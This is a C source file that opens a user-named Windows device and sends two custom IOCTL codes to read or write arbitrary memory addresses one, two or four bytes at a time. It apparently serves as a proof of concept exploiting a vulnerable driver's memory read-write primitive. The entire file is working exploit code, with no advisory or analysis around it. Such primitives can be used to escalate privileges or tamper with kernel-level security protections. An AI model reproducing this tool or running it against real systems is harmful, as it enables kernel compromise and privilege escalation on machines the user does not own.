#include <stdint.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

#define IOCTL_READ_ROUTINE  0x80002048
#define IOCTL_WRITE_ROUTINE 0x8000204C

typedef struct _MEMORY_OPERATION {
    uint8_t  gap1[8];
    uint64_t address;
    uint8_t  gap2[4];
    uint32_t offset;
    uint32_t size;
    uint32_t data;
    uint8_t  gap3[16];
} MEMORY_OPERATION, *PMEMORY_OPERATION;

BOOL ReadUint8(HANDLE hDevice, uintptr_t address, uint8_t* buffer)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint8_t);
    if (!DeviceIoControl(hDevice, 0x80002048, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    *buffer = operation.data;
    return TRUE;
}

BOOL ReadUint16(HANDLE hDevice, uintptr_t address, uint16_t* buffer)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint16_t);
    if (!DeviceIoControl(hDevice, 0x80002048, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    *buffer = operation.data;
    return TRUE;
}

BOOL ReadUint32(HANDLE hDevice, uintptr_t address, uint32_t* buffer)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint32_t);
    if (!DeviceIoControl(hDevice, 0x80002048, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    *buffer = operation.data;
    return TRUE;
}

BOOL ReadMemory(HANDLE hDevice, uintptr_t address, void* buffer, size_t size)
{
    for (size_t i = 0; i < size; ++i)
    {
        if (!ReadUint8(hDevice, address + i, (uint8_t*)buffer + i))
        {
            return FALSE;
        }
    }
    return TRUE;
}

BOOL WriteUint8(HANDLE hDevice, uintptr_t address, uint8_t value)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint8_t);
    operation.data = value;
    if (!DeviceIoControl(hDevice, 0x8000204C, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    return TRUE;
}

BOOL WriteUint16(HANDLE hDevice, uintptr_t address, uint16_t value)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint16_t);
    operation.data = value;
    if (!DeviceIoControl(hDevice, 0x8000204C, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    return TRUE;
}

BOOL WriteUint32(HANDLE hDevice, uintptr_t address, uint32_t value)
{
    MEMORY_OPERATION operation;
    memset(&operation, 0, sizeof(operation));
    operation.address = address;
    operation.size = sizeof(uint32_t);
    operation.data = value;
    if (!DeviceIoControl(hDevice, 0x8000204C, &operation, sizeof(operation), &operation, sizeof(operation), NULL, NULL))
    {
        return FALSE;
    }
    return TRUE;
}

int wmain(int argc, wchar_t* argv[])
{
    if (argc < 5)
    {
        printf("[-] Usage:\n");
        printf("    Read:  %ls <device path> read <address> <size (1|2|4)>\n", argv[0]);
        printf("    Write: %ls <device path> write <address> <size (1|2|4)> <value>\n", argv[0]);
        return 1;
    }

    wchar_t* devicePath = argv[1];
    wchar_t* operation = argv[2];
    uintptr_t address = (uintptr_t)wcstoull(argv[3], NULL, 16);
    int size = _wtoi(argv[4]);
    
    BOOL isWrite = FALSE;
    if (_wcsicmp(operation, L"write") == 0)
    {
        isWrite = TRUE;
        if (argc < 6)
        {
            printf("[-] Missing value for write operation.\n");
            return 1;
        }
    }
    else if (_wcsicmp(operation, L"read") != 0)
    {
        printf("[-] Invalid operation: %ls. Use 'read' or 'write'.\n", operation);
        return 1;
    }

    if (size != 1 && size != 2 && size != 4)
    {
        printf("[-] Invalid size: %d. Must be 1, 2, or 4.\n", size);
        return 1;
    }

    HANDLE hDevice = CreateFileW(
        devicePath,
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hDevice == INVALID_HANDLE_VALUE)
    {
        printf("[-] Failed to open device handle. Error: %lu\n", GetLastError());
        return 1;
    }

    printf("[+] Successfully obtained handle to device interface.\n");

    if (isWrite)
    {
        uint32_t value = (uint32_t)wcstoul(argv[5], NULL, 16);
        BOOL success = FALSE;
        
        if (size == 1)
            success = WriteUint8(hDevice, address, (uint8_t)value);
        else if (size == 2)
            success = WriteUint16(hDevice, address, (uint16_t)value);
        else if (size == 4)
            success = WriteUint32(hDevice, address, value);

        if (!success)
        {
            printf("[-] Failed to write value. Error: %lu\n", GetLastError());
        }
        else
        {
            printf("[+] Successfully wrote 0x%X to 0x%llX\n", value, (unsigned long long)address);
        }
    }
    else
    {
        BOOL success = FALSE;
        uint32_t value = 0;

        if (size == 1)
        {
            uint8_t val8;
            success = ReadUint8(hDevice, address, &val8);
            value = val8;
        }
        else if (size == 2)
        {
            uint16_t val16;
            success = ReadUint16(hDevice, address, &val16);
            value = val16;
        }
        else if (size == 4)
        {
            success = ReadUint32(hDevice, address, &value);
        }

        if (!success)
        {
            printf("[-] Failed to read value. Error: %lu\n", GetLastError());
        }
        else
        {
            if (size == 1)
                printf("[+] Read value: 0x%02X\n", value);
            else if (size == 2)
                printf("[+] Read value: 0x%04X\n", value);
            else if (size == 4)
                printf("[+] Read value: 0x%08X\n", value);
        }
    }

    CloseHandle(hDevice);
    return 0;
}
